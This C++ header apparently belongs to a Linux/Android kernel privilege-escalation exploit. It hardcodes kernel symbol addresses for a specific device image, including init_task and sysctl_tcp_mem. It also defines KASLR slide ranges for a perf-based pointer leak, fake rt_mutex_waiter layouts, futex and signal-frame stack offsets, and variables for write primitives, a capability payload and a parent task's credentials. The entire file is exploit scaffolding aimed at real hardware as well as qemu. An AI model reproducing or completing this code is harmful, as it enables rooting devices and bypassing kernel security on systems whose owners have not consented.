#pragma once
#include <atomic>
#include "tools.h"
// 伪 waiter（rt_mutex_waiter）
inline std::vector<unsigned long> WAITER;
//所有waiter布局
constexpr unsigned long WAITER_LAYOUT_CNT = 3; // waiter布局数量
inline std::vector<std::vector<unsigned long>> waiter_layout(WAITER_LAYOUT_CNT);

// qemu 常量。真机在 init_addrs.cpp 的 real_addr() 覆盖。
inline unsigned long LINK_DATA_START     = 0xffffffc012f63000;  // _sdata（XYAO 104.2.0.248 镜像）
inline unsigned long LINK_DATA_END       = 0xffffffc013af0000;  // _end：.bss 尾后的对齐填充，仍可写
inline unsigned long LINK_BSS_START      = 0xffffffc013586008;  // __bss_start
inline unsigned long LINK_BSS_STOP       = 0xffffffc013ae33e0;  // __bss_stop
constexpr unsigned long LINK_TEXT        = 0xffffffc010000000;  // _text
inline unsigned long LINK_INIT_TASK      = 0xffffffc0134f3180;  // &init_task
inline unsigned long LINK_LOCK_START     = LINK_BSS_START;
// 槽位区：__bss_start 之后的链接填充区（无符号）。下个符号在+0x7F8
// 末尾留一部分 Prim 构造函数、无寄生写原语（Prim2）构造等。
constexpr unsigned long LINK_SLOT_SIZE   = 48; // sizeof(rt_mutex)
constexpr unsigned long LINK_SLOT_MAX    = 78; // 可用 SLOT 0..78；+0xed0 给 maxlen 寄生写，+0xfe0 给 CAP payload
inline unsigned long LINK_TCPMEM_DATA    = 0xffffffc0134ab538; // ipv4_table[4].data
inline unsigned long LINK_SYSCTL_TCP_MEM = 0xffffffc012f96678; // sysctl_tcp_mem

// 线性映射（VA_BITS=39）：task_struct/cred 等 slab 对象应该在这里（还没测试）
constexpr unsigned long LINK_LINEAR_START = 0xffffff8000000000UL; // PAGE_OFFSET = -(1<<39)
constexpr unsigned long LINK_LINEAR_END   = 0xffffffc000000000UL; // PAGE_END   = -(1<<38)

// perf 泄漏用的常量
inline unsigned long LINK_TEXTOFF    = 0; // LINK_TEXT在2MiB内的偏移，注意boot.img逆向恢复的符号没这个偏移，那是逆向工具的问题；靶场也没有
constexpr unsigned long MIN_SLIDE  = 64UL  << 30; // kaslr.c: offset = BIT(36) + (seed & 0x1FFE00000)
constexpr unsigned long MAX_SLIDE  = 192UL << 30;
constexpr unsigned long PERF_MAXP  = 1'000'000; // 采到的内核指针数上限
inline unsigned long slide = 0;      // KASLR泄漏结果

//运行时地址（加上KASLR）
inline unsigned long SLOT = 0; //受环境变量和运行时控制
inline unsigned long LOCK;
inline unsigned long INIT_TASK;
inline unsigned long VICTIM;
inline unsigned long PAYLOAD;

inline unsigned long frq = rdcntfrq();//计数器频率

// lane 11 (lane sigframe)
constexpr unsigned long VREGS_OFF     = 16;        // fpsimd 记录里 vregs 的偏移（记录头 8+4+4）；实测记录 magic/size=0x46508001/0x210
inline int              WAITER_IDX    = 54;        // (0x4a0-0x2f0)/8：do_futex 内联 rt_waiter 到 vregs 的偏移
constexpr unsigned int  WANT_PGOFF    = 0xF60U;   // frame & 0xFFF：页边界切在 frame+0xA0（0x1000-0xA0）
constexpr unsigned long FRAME_OFF     = 0x80UL;    // ucontext* − 该值 = frame（内核 regs[2]；rt_sigframe.info=0x80）
constexpr unsigned long MAP_FILE_LEN  = 0x20000UL;  // 取值范围大概 = (ss_size+1KiB(ss_size运行时自动校准), store_file_size)
constexpr unsigned long SS_SIZE       = 0x10000UL;  // ss_size 初值，运行时自动校准。为防止栈溢出，默认64KiB

//阻塞源
inline int store_fd = -1; //阻塞文件
inline const char* STORE_PATH = "/mnt1/erblk"; //真机init_addr()改
constexpr unsigned long STORE_FILE_SIZE = 0x400'000UL;   // 4 MiB，信号栈完全够用

//信号handler
extern "C" {
inline std::atomic<unsigned long> sigframe = 0; //信号帧
inline bool check_mode = false; //ss_size校准用
}
inline std::atomic<bool> w_done{}; //信号处理函数涂完栈设置
inline std::atomic<bool> w_ready{}; //W 从 tgkill 返回、vregs 已落栈后在用户态自旋，告诉主线程可以消费
inline std::atomic<unsigned long> g_kstack_top{0}; // W 线程内核栈顶（perf SP 泄漏得到；vregs/fake_lock 的栈地址由此推出）

//零寄生写原语构造用
inline unsigned long parent_task_cred{};
